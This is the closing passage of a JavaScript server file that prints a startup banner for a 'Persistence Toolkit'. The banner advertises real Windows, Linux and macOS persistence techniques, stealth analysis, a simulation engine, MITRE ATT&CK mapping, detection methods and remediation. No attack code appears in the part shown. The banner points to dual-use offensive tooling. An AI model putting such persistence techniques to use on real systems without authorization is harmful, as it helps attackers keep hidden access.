║   For AUTHORIZED security testing only!                        ║
║                                                               ║
║   Features:                                                   ║
║   • ${techniques.length} Real Persistence Techniques                     ║
║   • Windows (${techniques.filter(t => t.platform === 'windows').length})               ║
║   • Linux (${techniques.filter(t => t.platform === 'linux').length})                 ║
║   • macOS (${techniques.filter(t => t.platform === 'macos').length})                 ║
║   • MITRE ATT&CK Mapping                                      ║
║   • Detection Methods                                         ║
║   • Remediation Procedures                                    ║
║   • Risk Scoring                                              ║
║   • Stealth Level Analysis                                    ║
║   • Simulation Engine                                         ║
║   • Audit Report Generator                                     ║
║   • Authentication Required                                   ║
║   • Full Audit Logging                                        ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                          ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

logger.info('Persistence Toolkit started', { port: PORT, mode: 'REAL', totalTechniques: techniques.length });

export { server };
